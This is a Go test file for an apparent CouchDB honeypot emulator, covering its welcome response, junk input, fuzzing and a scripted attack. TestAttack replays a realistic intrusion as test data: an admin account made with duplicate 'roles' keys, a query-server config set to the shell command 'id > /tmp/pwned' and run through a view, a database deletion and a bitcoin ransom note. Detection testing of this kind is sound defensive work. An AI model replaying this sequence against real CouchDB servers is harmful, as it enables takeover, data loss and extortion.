package couchdb

import (
	"fmt"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/services/net/wire/wiretest"
	"github.com/the-it-dept/honeypot/internal/testkit"
)

func req(line, body string) string {
	return fmt.Sprintf("%s HTTP/1.1\r\nHost: x\r\nConnection: close\r\nAuthorization: Basic YWRtaW46YWRtaW4=\r\nContent-Length: %d\r\n\r\n%s", line, len(body), body)
}

func TestWelcome(t *testing.T) {
	s := wiretest.Make(t, New)
	c := wiretest.Dial(t, s, "couchdb")
	c.Send("GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
	got := c.All()
	if !strings.HasPrefix(got, "HTTP/1.1 200 OK\r\nCache-Control: must-revalidate\r\nContent-Length: ") || !strings.Contains(got, `{"couchdb":"Welcome","version":"3.3.3","git_sha":"40afbcfc7","uuid":"`) || strings.Contains(got, "Content-Length: \r\n") {
		t.Errorf("%q", got)
	}
	c.End()
	c = wiretest.Dial(t, s, "couchdb")
	c.Send("GET /_all_dbs HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
	if got := c.All(); !strings.HasSuffix(got, "\r\n\r\n{\"error\":\"unauthorized\",\"reason\":\"You are not a server admin.\"}\n") {
		t.Errorf("%q", got)
	}
	c.End()
}

// The usual attack: make an administrator, set a query server, run it through a view, wipe a database, leave a note.
func TestAttack(t *testing.T) {
	s := wiretest.Make(t, New)
	var all []event.Event
	for _, q := range []struct{ line, body, want string }{
		{"PUT /_users/org.couchdb.user:evil", `{"type":"user","name":"evil","roles":["_admin"],"roles":[],"password":"evil1"}`, "HTTP/1.1 201 Created"},
		{"GET /_all_dbs", "", `["_replicator","_users","deployments","experiments"]`},
		{"GET /deployments/gateway", "", "postgresql://gateway:"},
		{"PUT /_node/_local/_config/query_servers/cmd", `"id > /tmp/pwned"`, "\r\n\r\n\"\"\n"},
		{"PUT /tmpdb", "", `{"ok":true}`},
		{"PUT /tmpdb/_design/x", `{"language":"cmd","views":{"a":{"map":""}}}`, `"id":"_design/x"`},
		{"GET /tmpdb/_design/x/_view/a", "", "os_process_error"},
		{"DELETE /experiments", "", `{"ok":true}`},
		{"PUT /experiments/x", "{}", "Database does not exist."},
		{"POST /tmpdb", `{"note":"Your data is backed up. Send 0.01 BTC to restore it"}`, `"ok":true`},
		{"GET /tmpdb/_all_docs?include_docs=true", "", `"total_rows":2`},
	} {
		c := wiretest.Dial(t, s, "couchdb")
		c.Send(req(q.line, q.body))
		if got := c.All(); !strings.Contains(got, q.want) {
			t.Errorf("%s: %q", q.line, got)
		}
		all = append(all, c.End()...)
	}
	wiretest.Login(t, all, "admin", "admin")
	wiretest.Find(t, all, "account.created", nil)
	wiretest.Find(t, all, "ransom.note", nil)
	wiretest.Find(t, all, event.Command, func(e event.Event) bool { return strings.HasPrefix(e.Command, "id > /tmp/pwned") })
	wiretest.Find(t, all, event.FileUpload, func(e event.Event) bool { return e.File == "/tmp/pwned" })
}

func TestJunk(t *testing.T) {
	wiretest.Junk(t, wiretest.Make(t, New), req("PUT /a/b", strings.Repeat("[", 100000)), req("POST /_bulk_docs", "{}"), req("PUT /_node/_local/_config/a/b", "1"), req("GET //%ff/../..", ""), req("POST /experiments/_bulk_docs", `{"docs":[1,null,{"_id":3}]}`), req("PUT /_users/x", `{"name":{}}`))
}

func FuzzServe(f *testing.F) {
	f.Add("PUT /experiments/x?rev=1", `{"a":[1,{"b":null}]}`)
	f.Add("POST /experiments/_bulk_docs", `{"docs":[{"_id":"q"}]}`)
	f.Add("GET /experiments/_find", `{"selector":{}}`)
	f.Add("POST /_replicate", `{"source":"http://192.0.2.1/x","target":{"url":"x"}}`)
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	s, _ := New(d)
	f.Fuzz(func(t *testing.T, line, body string) { wiretest.Script(t, s, []byte(req(line, body))) })
}
